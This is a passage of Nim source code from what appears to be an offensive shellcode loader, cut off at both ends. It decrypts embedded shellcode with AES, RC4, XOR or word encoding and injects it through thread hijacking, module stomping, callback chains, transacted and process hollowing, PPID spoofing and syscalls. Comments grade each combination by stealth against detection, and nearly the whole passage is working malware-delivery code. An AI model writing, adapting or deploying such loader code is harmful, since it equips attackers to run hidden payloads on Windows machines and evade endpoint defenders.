    # Decrypt/decode shellcode based on encryption mode
    if EMBEDDED_SHELLCODE == "":
      when defined(VERBOSE):
        echo "[!] No embedded shellcode"
      quit(1)

    var shellcode: seq[byte]

    when USE_AES_ENCRYPT:
      # AES-256-CTR decryption
      when defined(VERBOSE):
        echo "[*] Decrypting shellcode with AES-256-CTR..."

      var key: array[32, byte]
      var iv: array[16, byte]

      # Parse key and IV from hex strings
      for i in 0..<32:
        let hexByte = EMBEDDED_KEY_STR[i*2 .. i*2+1]
        key[i] = byte(parseHexInt(hexByte))

      for i in 0..<16:
        let hexByte = EMBEDDED_IV_STR[i*2 .. i*2+1]
        iv[i] = byte(parseHexInt(hexByte))

      let encryptedStr = decode(EMBEDDED_SHELLCODE)
      var encryptedData = newSeq[byte](encryptedStr.len)
      for i in 0..<encryptedStr.len:
        encryptedData[i] = byte(encryptedStr[i])

      shellcode = aesDecrypt(encryptedData, key, iv)

    elif USE_RC4_ENCRYPT:
      # RC4 decryption
      when defined(VERBOSE):
        echo "[*] Decrypting shellcode with RC4..."

      # Parse key from hex string (32 bytes)
      var keySeq = newSeq[byte](32)
      for i in 0..<32:
        let hexByte = EMBEDDED_KEY_STR[i*2 .. i*2+1]
        keySeq[i] = byte(parseHexInt(hexByte))

      let encryptedStr = decode(EMBEDDED_SHELLCODE)
      var encryptedData = newSeq[byte](encryptedStr.len)
      for i in 0..<encryptedStr.len:
        encryptedData[i] = byte(encryptedStr[i])

      shellcode = rc4Decrypt(encryptedData, keySeq)

    elif USE_XOR_ENCRYPT:
      # XOR decryption
      when defined(VERBOSE):
        echo "[*] Decrypting shellcode with XOR..."

      # Parse XOR key from hex string (16 bytes)
      let keyLen = EMBEDDED_KEY_STR.len div 2
      var keySeq = newSeq[byte](keyLen)
      for i in 0..<keyLen:
        let hexByte = EMBEDDED_KEY_STR[i*2 .. i*2+1]
        keySeq[i] = byte(parseHexInt(hexByte))

      let encryptedStr = decode(EMBEDDED_SHELLCODE)
      var encryptedData = newSeq[byte](encryptedStr.len)
      for i in 0..<encryptedStr.len:
        encryptedData[i] = byte(encryptedStr[i])

      shellcode = xorShellcodeDecrypt(encryptedData, keySeq)

    elif USE_WORD_ENCODING:
      # Word decoding
      when defined(VERBOSE):
        echo "[*] Decoding shellcode from English words..."

      shellcode = wordDecode(EMBEDDED_SHELLCODE)

    else:
      # No encryption - just base64 decode
      when defined(VERBOSE):
        echo "[*] Decoding plain shellcode..."

      let decodedStr = decode(EMBEDDED_SHELLCODE)
      shellcode = newSeq[byte](decodedStr.len)
      for i in 0..<decodedStr.len:
        shellcode[i] = byte(decodedStr[i])

    when defined(VERBOSE):
      echo &"[*] Shellcode size: {shellcode.len} bytes"
      echo "[*] Injecting shellcode..."

    # === WAITING THREAD HIJACKING MODE: Inject via stack return address overwrite ===
    # (Plain WTH only - if combined with Caro-Kann/XOR2, use Caro-Kann block instead)
    when USE_THREAD_HIJACK and not USE_CARO_KANN and not USE_CARO_INLINE:
      when defined(VERBOSE):
        echo "[*] Using Waiting Thread Hijacking (WTH) technique"
        echo "[*] Will hijack a thread in WrQueue state"

      # WTH requires remote injection (spawn or inject)
      when SPAWN_PROCESS_PATH != "" or INJECT_PROCESS_NAME != "":
        # WTH will build context-aware wrapper internally (after allocating memory)
        when defined(VERBOSE):
          echo "[*] WTH will build context initialization wrapper during injection..."

        var pi: PROCESS_INFORMATION

        # MODE 1: Spawn new process
        when SPAWN_PROCESS_PATH != "":
          when defined(VERBOSE):
            echo &"[*] WTH injection mode: spawning {SPAWN_PROCESS_PATH}"

          when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
            pi = spawnSuspended(SPAWN_PROCESS_PATH)
            if pi.hProcess == 0:
              when defined(VERBOSE): echo "[!] CreateProcess failed"
              quit(1)
          else:
            var si: STARTUPINFOA
            si.cb = cast[DWORD](sizeof(STARTUPINFOA))

            var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
            cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
            cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

            if CreateProcessA(
              nil,
              cast[LPSTR](addr cmdLine[0]),
              nil,
              nil,
              FALSE,
              CREATE_SUSPENDED,
              nil,
              nil,
              addr si,
              addr pi
            ) == 0:
              when defined(VERBOSE):
                echo &"[!] CreateProcess failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Spawned process PID: {pi.dwProcessId}"

          # WTH-specific: Resume process early to let it initialize thread pool
          when defined(VERBOSE):
            echo "[*] Resuming process to initialize thread pool workers..."
          discard ResumeThread(pi.hThread)

          # Give the process time to initialize and create thread pool workers
          when defined(VERBOSE):
            echo "[*] Waiting for thread pool initialization (5000ms)..."
          Sleep(5000)

        # MODE 2: Inject into existing process
        elif INJECT_PROCESS_NAME != "":
          when defined(VERBOSE):
            echo &"[*] WTH injection mode: finding process {INJECT_PROCESS_NAME}"

          # Get current username for filtering
          var currentUser: array[256, char]
          var userSize: DWORD = 256
          if GetUserNameA(cast[LPSTR](addr currentUser), addr userSize) == 0:
            when defined(VERBOSE):
              echo &"[!] GetUserName failed: {GetLastError()}"
            quit(1)

          let currentUsername = ($cast[cstring](addr currentUser)).toLowerAscii()
          when defined(VERBOSE):
            echo &"[*] Current user: {currentUsername}"

          # Enumerate processes using Toolhelp32
          let hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if hSnapshot == INVALID_HANDLE_VALUE:
            when defined(VERBOSE):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var pe32: PROCESSENTRY32
          pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var foundPID: DWORD = 0
          if Process32First(hSnapshot, addr pe32) != 0:
            while true:
              let procName = ($cast[cstring](addr pe32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                # Found matching process name, check if same user
                let hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe32.th32ProcessID)
                if hProc != 0:
                  var hToken: HANDLE
                  if OpenProcessToken(hProc, TOKEN_QUERY, addr hToken) != 0:
                    var userInfo: array[1024, byte]
                    var returnLength: DWORD
                    if GetTokenInformation(hToken, cast[TOKEN_INFORMATION_CLASS](1), cast[PVOID](addr userInfo), 1024, addr returnLength) != 0:
                      var userName: array[256, char]
                      var userNameSize: DWORD = 256
                      var domainName: array[256, char]
                      var domainSize: DWORD = 256
                      var sidType: SID_NAME_USE

                      let pTokenUser = cast[ptr TOKEN_USER](addr userInfo)
                      if LookupAccountSidA(nil, pTokenUser.User.Sid, cast[LPSTR](addr userName), addr userNameSize,
                                          cast[LPSTR](addr domainName), addr domainSize, addr sidType) != 0:
                        let procUsername = ($cast[cstring](addr userName)).toLowerAscii()
                        if procUsername == currentUsername:
                          foundPID = pe32.th32ProcessID
                          when defined(VERBOSE):
                            echo &"[+] Found matching process: {procName} (PID {foundPID}, User: {procUsername})"
                          CloseHandle(hToken)
                          CloseHandle(hProc)
                          break
                    CloseHandle(hToken)
                  CloseHandle(hProc)

              if Process32Next(hSnapshot, addr pe32) == 0:
                break

          CloseHandle(hSnapshot)

          if foundPID == 0:
            when defined(VERBOSE):
              echo &"[!] No matching process found for {INJECT_PROCESS_NAME} with user {currentUsername}"
            quit(1)

          pi.dwProcessId = foundPID
          pi.hProcess = 0  # Not needed for WTH
          when defined(VERBOSE):
            echo &"[+] Target process PID: {foundPID}"

        # Execute WTH injection
        when defined(VERBOSE):
          echo "[*] Executing thread hijacking..."

        # Optionally wrap shellcode with CoE wrapper if --coe-wrapper flag enabled
        when USE_COE_WRAPPER:
          when defined(VERBOSE):
            echo "[*] CoE wrapper enabled - wrapping shellcode"

          # 7-byte wrapper: call shellcode (5 bytes) + infinite loop (2 bytes)
          var wthCoeBytes: seq[byte] = @[
            0xE8'u8, 0x02'u8, 0x00'u8, 0x00'u8, 0x00'u8,  # call +2
            0xEB'u8, 0xFE'u8                               # jmp $ (infinite loop)
          ]
          let wrappedShellcode = wthCoeBytes & shellcode

          when defined(VERBOSE):
            echo &"[*] Wrapped shellcode with 7-byte CoE stub: {wrappedShellcode.len} bytes total"

          if not executeWTHInjection(pi.dwProcessId, wrappedShellcode):
            when defined(VERBOSE):
              echo "[!] WTH injection failed"
            when SPAWN_PROCESS_PATH != "":
              discard TerminateProcess(pi.hProcess, 1)
            quit(1)
        else:
          when defined(VERBOSE):
            echo "[*] CoE wrapper disabled - using raw shellcode"

          if not executeWTHInjection(pi.dwProcessId, shellcode):
            when defined(VERBOSE):
              echo "[!] WTH injection failed"
            when SPAWN_PROCESS_PATH != "":
              discard TerminateProcess(pi.hProcess, 1)
            quit(1)

        when defined(VERBOSE):
          echo "[+] WTH injection successful!"

        # Clean up handles for spawned process (already resumed earlier for thread pool init)
        when SPAWN_PROCESS_PATH != "":
          CloseHandle(pi.hThread)
          CloseHandle(pi.hProcess)

        when defined(VERBOSE):
          echo "[+] Injection complete - target process will execute shellcode when hijacked thread wakes"

      else:
        # WTH requires remote injection
        when defined(VERBOSE):
          echo "[!] WTH requires --spawn-process or --inject-process"
        quit(1)

    # === MODULE STOMPING MODE: Map DLL, stomp entry point, execute ===
    elif USE_MODULE_STOMPING and not USE_FIBERS and not USE_FIBERS_MANUAL:
      # Check for Module Stomping combinations (TRIPLE combination has highest priority)
      when USE_CARO_INLINE and USE_TAIL_CALL_CHAIN:
        # MODULE STOMPING + CARO-INLINE + TAIL-CALL: ULTIMATE STEALTH (14/10)
        when defined(VERBOSE):
          echo "[*] Module Stomping + Caro-Kann Inline + Tail-Call Chain (ULTIMATE STEALTH!)"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
          echo "[*] Polymorphic XOR stub → DLL entry → Tail-call chain → Thread pool"

        # Generate random XOR key
        var xorKey: uint32 = cast[uint32](rand(high(int)))

        # Prepare DLL mapping
        let (success, info) = moduleStompPrepare(MODULE_STOMP_DLL, shellcode.len + 256)  # Extra space for stub
        if not success:
          when defined(VERBOSE):
            echo "[!] Module Stomping preparation failed"
          quit(1)

        # Setup Caro-Kann Inline (polymorphic) stub
        let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
        if stubAddr == nil:
          when defined(VERBOSE):
            echo "[!] Caro-Kann Inline setup failed"
          quit(1)

        when defined(VERBOSE):
          echo &"[+] Caro-Kann Inline stub ready at 0x{cast[ByteAddress](stubAddr):X}"
          echo &"[*] Stub size: {stubSize} bytes"

        # Change DLL entry point to RW
        var oldProtect: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(stubSize), PAGE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RW) failed: {GetLastError()}"
          quit(1)

        # Copy Caro-Kann stub to DLL entry point
        copyMem(info.entryPoint, stubAddr, stubSize)

        when defined(VERBOSE):
          echo &"[+] Copied {stubSize} bytes to {MODULE_STOMP_DLL} entry point"

        # Restore memory protection to RX
        if VirtualProtect(info.entryPoint, SIZE_T(stubSize), PAGE_EXECUTE_READ, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RX) failed: {GetLastError()}"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Restored memory protection"
          echo &"[+] Entry point: 0x{cast[int](info.entryPoint):X}"
          echo "[*] Executing via tail-call chain..."

        # Execute Caro-Kann stub via tail-call chain from DLL entry
        if not executeViaTailCallChain(info.entryPoint, stubSize):
          when defined(VERBOSE):
            echo "[!] Tail-call chain execution failed"
          quit(1)

        # Never reached for beacons (infinite loop in executeViaTailCallChain)
        when defined(VERBOSE):
          echo "[+] Module Stomping + Caro-Kann + Tail-call chain complete (ULTIMATE!)"

      elif USE_CARO_KANN and (USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES):
        # MODULE STOMPING + CARO-KANN + CALLBACK: Ultimate stealth combination
        var callbackType = ""
        when USE_ENUM_MONITORS:
          callbackType = "EnumDisplayMonitors"
        elif USE_ENUM_FONTS:
          callbackType = "EnumFontFamilies"
        elif USE_ENUM_LOCALES:
          callbackType = "EnumSystemLocales"

        when defined(VERBOSE):
          echo &"[*] Module Stomping + Caro-Kann + {callbackType} mode (TRIPLE COMBO)"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Generate random XOR key
        var xorKey: uint32 = cast[uint32](rand(high(int)))

        if not moduleStompCaroKannCallback(shellcode, MODULE_STOMP_DLL, xorKey, callbackType):
          when defined(VERBOSE):
            echo &"[!] Module Stomping + Caro-Kann + {callbackType} failed"
          quit(1)

        when defined(VERBOSE):
          echo &"[+] Module Stomping + Caro-Kann + {callbackType} complete"

      elif USE_CALLBACK_CHAIN and USE_CARO_INLINE:
        # MODULE STOMPING + CALLBACK CHAIN + CARO-INLINE: MAXIMUM STEALTH (13.5/10)
        when defined(VERBOSE):
          echo "[*] Module Stomping + Callback Chain + Caro-Inline (MAXIMUM STEALTH!)"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"
          echo "[*] 14 callbacks → combase.dll entry (Caro-Inline stub) → decrypt → execute"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Generate random XOR key
        var xorKey: uint32 = cast[uint32](rand(high(int)))

        if not moduleStompCaroInlineCallbackChain(shellcode, MODULE_STOMP_DLL, xorKey):
          when defined(VERBOSE):
            echo "[!] Module Stomping + Callback Chain + Caro-Inline failed"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Module Stomping + Callback Chain + Caro-Inline complete (13.5/10 STEALTH!)"

      elif USE_CALLBACK_CHAIN:
        # MODULE STOMPING + CALLBACK CHAIN: Deep call stack + DLL attribution
        when defined(VERBOSE):
          echo "[*] Module Stomping + Callback Chain"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"
          echo "[*] 14 callbacks → combase.dll entry → shellcode"

        if not moduleStompCallbackChain(shellcode, MODULE_STOMP_DLL):
          when defined(VERBOSE):
            echo "[!] Module Stomping + Callback Chain failed"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Module Stomping + Callback Chain complete"

      elif USE_CARO_INLINE:
        # MODULE STOMPING + CARO-KANN XOR2: Stomp entry point with inline-generated decryptor stub
        when defined(VERBOSE):
          echo "[*] Module Stomping + Caro-Kann Inline (polymorphic) mode"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Generate random XOR key
        var xorKey: uint32 = cast[uint32](rand(high(int)))

        if not moduleStompCaroKannXor2(shellcode, MODULE_STOMP_DLL, xorKey):
          when defined(VERBOSE):
            echo "[!] Module Stomping + Caro-Kann Inline (polymorphic) failed"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Module Stomping + Caro-Kann Inline (polymorphic) complete"

      elif USE_CARO_KANN:
        # MODULE STOMPING + CARO-KANN: Stomp entry point with Caro-Kann decryptor stub
        when defined(VERBOSE):
          echo "[*] Module Stomping + Caro-Kann mode"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Generate random XOR key
        var xorKey: uint32 = cast[uint32](rand(high(int)))

        if not moduleStompCaroKann(shellcode, MODULE_STOMP_DLL, xorKey):
          when defined(VERBOSE):
            echo "[!] Module Stomping + Caro-Kann failed"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Module Stomping + Caro-Kann complete"

      elif USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES:
        # MODULE STOMPING + CALLBACK: Use stomped entry point as callback function
        var callbackType = ""
        when USE_ENUM_MONITORS:
          callbackType = "EnumDisplayMonitors"
        elif USE_ENUM_FONTS:
          callbackType = "EnumFontFamilies"
        elif USE_ENUM_LOCALES:
          callbackType = "EnumSystemLocales"

        when defined(VERBOSE):
          echo &"[*] Module Stomping + {callbackType} mode"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"

        if not moduleStompCallback(shellcode, MODULE_STOMP_DLL, callbackType):
          when defined(VERBOSE):
            echo &"[!] Module Stomping + {callbackType} failed"
          quit(1)

        when defined(VERBOSE):
          echo &"[+] Module Stomping + {callbackType} complete"

      elif USE_TAIL_CALL_CHAIN:
        # MODULE STOMPING + TAIL-CALL CHAIN: DLL attribution + callstack spoofing
        when defined(VERBOSE):
          echo "[*] Using Module Stomping + Tail-Call Chain (MAXIMUM STEALTH)"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"
          echo "[*] Stomped entry point → Tail-call chain → Thread pool"

        # Stomp DLL entry point with shellcode
        let (success, info) = moduleStompPrepare(MODULE_STOMP_DLL, shellcode.len)
        if not success:
          when defined(VERBOSE):
            echo "[!] Module Stomping preparation failed"
          quit(1)

        # Change entry point to RW for writing
        var oldProtect: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), PAGE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RW) failed: {GetLastError()}"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Changed entry point to RW"

        # Copy shellcode to DLL entry point
        copyMem(info.entryPoint, unsafeAddr shellcode[0], shellcode.len)

        when defined(VERBOSE):
          echo &"[+] Wrote {shellcode.len} bytes to entry point"

        # Restore memory protection to RX
        if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), PAGE_EXECUTE_READ, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RX) failed: {GetLastError()}"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Restored memory protection"
          echo &"[+] Entry point address: 0x{cast[int](info.entryPoint):X}"
          echo "[*] Executing via tail-call chain..."

        # Execute via tail-call chain from stomped DLL entry
        if not executeViaTailCallChain(info.entryPoint, shellcode.len):
          when defined(VERBOSE):
            echo "[!] Tail-call chain execution failed"
          quit(1)

        # Never reached for beacons (infinite loop in executeViaTailCallChain)
        when defined(VERBOSE):
          echo "[+] Module Stomping + Tail-call chain complete"

      else:
        # PLAIN MODULE STOMPING: Standard implementation
        when defined(VERBOSE):
          echo "[*] Using Module Stomping technique"
          echo &"[*] DLL: {MODULE_STOMP_DLL}"

        if not moduleStomp(shellcode, MODULE_STOMP_DLL):
          when defined(VERBOSE):
            echo "[!] Module Stomping failed"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Module Stomping complete"

    # === TRANSACTED HOLLOWING + CARO-INLINE: Polymorphic decryptor stub ===
    elif USE_TRANSACTED_HOLLOWING and USE_CARO_INLINE:
      when HOLLOW_TARGET_PATH == "":
        {.fatal: "Transacted Hollowing requires a target process path".}

      when defined(VERBOSE):
        echo "[*] Using Transacted Hollowing + Caro-Kann Inline (polymorphic)"
        echo &"[*] Target process: {HOLLOW_TARGET_PATH}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

      # Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      var pi: PROCESS_INFORMATION

      when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
        pi = spawnSuspended(HOLLOW_TARGET_PATH)
        if pi.hProcess == 0:
          when defined(VERBOSE): echo "[!] CreateProcess failed"
          quit(1)
      else:
        var si: STARTUPINFOA
        si.cb = cast[DWORD](sizeof(STARTUPINFOA))

        var cmdLine = newString(HOLLOW_TARGET_PATH.len + 1)
        cmdLine[0 ..< HOLLOW_TARGET_PATH.len] = HOLLOW_TARGET_PATH
        cmdLine[HOLLOW_TARGET_PATH.len] = '\0'

        if CreateProcessA(nil, cast[LPSTR](addr cmdLine[0]), nil, nil, FALSE,
                         CREATE_SUSPENDED, nil, nil, addr si, addr pi) == 0:
          when defined(VERBOSE):
            echo &"[!] CreateProcess failed: {GetLastError()}"
          quit(1)

      when defined(VERBOSE):
        echo &"[+] Created suspended process: PID {pi.dwProcessId}"

      if not transactedHollowCaroKannXor2(pi, shellcode, xorKey, cast[DWORD](CARO_SLEEP_MS)):
        when defined(VERBOSE):
          echo "[!] Transacted Hollowing + Caro-Inline failed"
        discard TerminateProcess(pi.hProcess, 1)
        quit(1)

      when defined(VERBOSE):
        echo "[+] Transacted Hollowing + Caro-Inline successful"
        echo "[*] Resuming process - decryptor stub will execute"

      discard ResumeThread(pi.hThread)

      CloseHandle(pi.hThread)
      CloseHandle(pi.hProcess)

    # === TRANSACTED HOLLOWING + CARO-KANN: Static decryptor stub ===
    elif USE_TRANSACTED_HOLLOWING and USE_CARO_KANN:
      when HOLLOW_TARGET_PATH == "":
        {.fatal: "Transacted Hollowing requires a target process path".}

      when defined(VERBOSE):
        echo "[*] Using Transacted Hollowing + Caro-Kann (static stub)"
        echo &"[*] Target process: {HOLLOW_TARGET_PATH}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

      # Generate random XOR key and encrypt shellcode
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      when defined(VERBOSE):
        echo "[*] XOR encrypting shellcode..."
      var encryptedShellcode = xorEncrypt(shellcode, xorKey)

      var pi: PROCESS_INFORMATION

      when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
        pi = spawnSuspended(HOLLOW_TARGET_PATH)
        if pi.hProcess == 0:
          when defined(VERBOSE): echo "[!] CreateProcess failed"
          quit(1)
      else:
        var si: STARTUPINFOA
        si.cb = cast[DWORD](sizeof(STARTUPINFOA))

        var cmdLine = newString(HOLLOW_TARGET_PATH.len + 1)
        cmdLine[0 ..< HOLLOW_TARGET_PATH.len] = HOLLOW_TARGET_PATH
        cmdLine[HOLLOW_TARGET_PATH.len] = '\0'

        if CreateProcessA(nil, cast[LPSTR](addr cmdLine[0]), nil, nil, FALSE,
                         CREATE_SUSPENDED, nil, nil, addr si, addr pi) == 0:
          when defined(VERBOSE):
            echo &"[!] CreateProcess failed: {GetLastError()}"
          quit(1)

      when defined(VERBOSE):
        echo &"[+] Created suspended process: PID {pi.dwProcessId}"

      if not transactedHollowCaroKann(pi, encryptedShellcode, xorKey):
        when defined(VERBOSE):
          echo "[!] Transacted Hollowing + Caro-Kann failed"
        discard TerminateProcess(pi.hProcess, 1)
        quit(1)

      when defined(VERBOSE):
        echo "[+] Transacted Hollowing + Caro-Kann successful"
        echo "[*] Resuming process - decryptor stub will execute"

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var suspendCount: ULONG
        let status = NtResumeThread(pi.hThread, addr suspendCount)
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: 0x{status:X}"
          discard TerminateProcess(pi.hProcess, 1)
          quit(1)
        when defined(VERBOSE):
          echo &"[+] NtResumeThread succeeded (suspend count: {suspendCount})"
      else:
        let resumeResult = ResumeThread(pi.hThread)
        if resumeResult == cast[DWORD](-1):
          when defined(VERBOSE):
            echo "[!] ResumeThread failed"
          discard TerminateProcess(pi.hProcess, 1)
          quit(1)

      CloseHandle(pi.hThread)
      CloseHandle(pi.hProcess)

    # === TRANSACTED HOLLOWING MODE: NTFS transaction section mapping ===
    elif USE_TRANSACTED_HOLLOWING:
      when HOLLOW_TARGET_PATH == "":
        {.fatal: "Transacted Hollowing requires a target process path".}

      when defined(VERBOSE):
        echo "[*] Using Transacted Hollowing technique"
        echo &"[*] Target process: {HOLLOW_TARGET_PATH}"

      var pi: PROCESS_INFORMATION

      when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
        pi = spawnSuspended(HOLLOW_TARGET_PATH)
        if pi.hProcess == 0:
          when defined(VERBOSE): echo "[!] CreateProcess failed"
          quit(1)
      else:
        var si: STARTUPINFOA
        si.cb = cast[DWORD](sizeof(STARTUPINFOA))

        var cmdLine = newString(HOLLOW_TARGET_PATH.len + 1)
        cmdLine[0 ..< HOLLOW_TARGET_PATH.len] = HOLLOW_TARGET_PATH
        cmdLine[HOLLOW_TARGET_PATH.len] = '\0'

        if CreateProcessA(nil, cast[LPSTR](addr cmdLine[0]), nil, nil, FALSE,
                         CREATE_SUSPENDED, nil, nil, addr si, addr pi) == 0:
          when defined(VERBOSE):
            echo &"[!] CreateProcess failed: {GetLastError()}"
          quit(1)

      when defined(VERBOSE):
        echo &"[+] Created suspended process: PID {pi.dwProcessId}"

      if not transactedHollow(pi, shellcode):
        when defined(VERBOSE):
          echo "[!] Transacted Hollowing failed"
        discard TerminateProcess(pi.hProcess, 1)
        quit(1)

      when defined(VERBOSE):
        echo "[+] Transacted Hollowing successful"

      CloseHandle(pi.hThread)
      CloseHandle(pi.hProcess)

    # === PROCESS HOLLOWING MODE: Replace legitimate process with shellcode ===
    elif USE_PROCESS_HOLLOWING and USE_CARO_INLINE:
      when defined(VERBOSE):
        echo "[*] Using Process Hollowing + Caro-Kann Inline (polymorphic)"
        echo &"[*] Target process: {HOLLOW_TARGET_PATH}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

      # Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      # Create suspended process
      var pi: PROCESS_INFORMATION

      when defined(VERBOSE):
        echo "[*] Creating suspended process..."

      when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
        pi = spawnSuspended(HOLLOW_TARGET_PATH)
        if pi.hProcess == 0:
          when defined(VERBOSE): echo "[!] CreateProcess failed"
          quit(1)
      else:
        var si: STARTUPINFOA
        si.cb = cast[DWORD](sizeof(STARTUPINFOA))

        var cmdLine = newString(HOLLOW_TARGET_PATH.len + 1)
        cmdLine[0 ..< HOLLOW_TARGET_PATH.len] = HOLLOW_TARGET_PATH
        cmdLine[HOLLOW_TARGET_PATH.len] = '\0'

        if CreateProcessA(nil, cast[LPSTR](addr cmdLine[0]), nil, nil, FALSE,
                         CREATE_SUSPENDED, nil, nil, addr si, addr pi) == 0:
          when defined(VERBOSE):
            echo &"[!] CreateProcess failed: {GetLastError()}"
          quit(1)

      when defined(VERBOSE):
        echo &"[+] Created suspended process: PID {pi.dwProcessId}"

      # Hollow process and inject Caro-Kann Inline (polymorphic) stub
      if not hollowProcessCaroKannXor2(pi, shellcode, xorKey, cast[DWORD](CARO_SLEEP_MS)):
        when defined(VERBOSE):
          echo "[!] Process hollowing + Caro-XOR2 failed"
        discard TerminateProcess(pi.hProcess, 1)
        quit(1)

      when defined(VERBOSE):
        echo "[+] Process hollowing + Caro-XOR2 successful"
        echo "[*] Resuming hollowed process..."

      # Resume process to execute stub at entry point
      discard ResumeThread(pi.hThread)

      # Clean up handles
      CloseHandle(pi.hThread)
      CloseHandle(pi.hProcess)

    elif USE_PROCESS_HOLLOWING and not USE_CARO_KANN:
      when defined(VERBOSE):
        echo "[*] Using Process Hollowing technique"
        echo &"[*] Target process: {HOLLOW_TARGET_PATH}"

      # Process hollowing creates a suspended process, unmaps original exe, injects shellcode
      var pi: PROCESS_INFORMATION

      when defined(VERBOSE):
        echo "[*] Creating suspended process..."

      when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
        pi = spawnSuspended(HOLLOW_TARGET_PATH)
        if pi.hProcess == 0:
          when defined(VERBOSE): echo "[!] CreateProcess failed"
          quit(1)
      else:
        var si: STARTUPINFOA
        si.cb = cast[DWORD](sizeof(STARTUPINFOA))

        var cmdLine = newString(HOLLOW_TARGET_PATH.len + 1)
        cmdLine[0 ..< HOLLOW_TARGET_PATH.len] = HOLLOW_TARGET_PATH
        cmdLine[HOLLOW_TARGET_PATH.len] = '\0'

        if CreateProcessA(
          nil,
          cast[LPSTR](addr cmdLine[0]),
          nil,
          nil,
          FALSE,
          CREATE_SUSPENDED,
          nil,
          nil,
          addr si,
          addr pi
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] CreateProcess failed: {GetLastError()}"
          quit(1)

      when defined(VERBOSE):
        echo &"[+] Created suspended process: PID {pi.dwProcessId}"

      # Hollow the process and inject shellcode
      if not hollowProcess(pi, shellcode):
        when defined(VERBOSE):
          echo "[!] Process hollowing failed"
        discard TerminateProcess(pi.hProcess, 1)
        quit(1)

      when defined(VERBOSE):
        echo "[+] Process hollowing successful - shellcode executing in legitimate process"

      # Clean up handles
      CloseHandle(pi.hThread)
      CloseHandle(pi.hProcess)

    # === CARO-KANN + PROCESS HOLLOWING: Encrypted shellcode in hollowed process ===
    elif USE_PROCESS_HOLLOWING and USE_CARO_KANN:
      when defined(VERBOSE):
        echo "[*] Using Caro-Kann + Process Hollowing"
        echo &"[*] Target process: {HOLLOW_TARGET_PATH}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

      # Generate random XOR key per-payload
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      # XOR encrypt the shellcode
      when defined(VERBOSE):
        echo "[*] XOR encrypting shellcode..."
      var encryptedShellcode = xorEncrypt(shellcode, xorKey)

      # Create suspended target process
      var pi: PROCESS_INFORMATION

      when defined(VERBOSE):
        echo "[*] Creating suspended process..."

      when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
        pi = spawnSuspended(HOLLOW_TARGET_PATH)
        if pi.hProcess == 0:
          when defined(VERBOSE): echo "[!] CreateProcess failed"
          quit(1)
      else:
        var si: STARTUPINFOA
        si.cb = cast[DWORD](sizeof(STARTUPINFOA))

        var cmdLine = newString(HOLLOW_TARGET_PATH.len + 1)
        cmdLine[0 ..< HOLLOW_TARGET_PATH.len] = HOLLOW_TARGET_PATH
        cmdLine[HOLLOW_TARGET_PATH.len] = '\0'

        if CreateProcessA(
          nil,
          cast[LPSTR](addr cmdLine[0]),
          nil,
          nil,
          FALSE,
          CREATE_SUSPENDED,
          nil,
          nil,
          addr si,
          addr pi
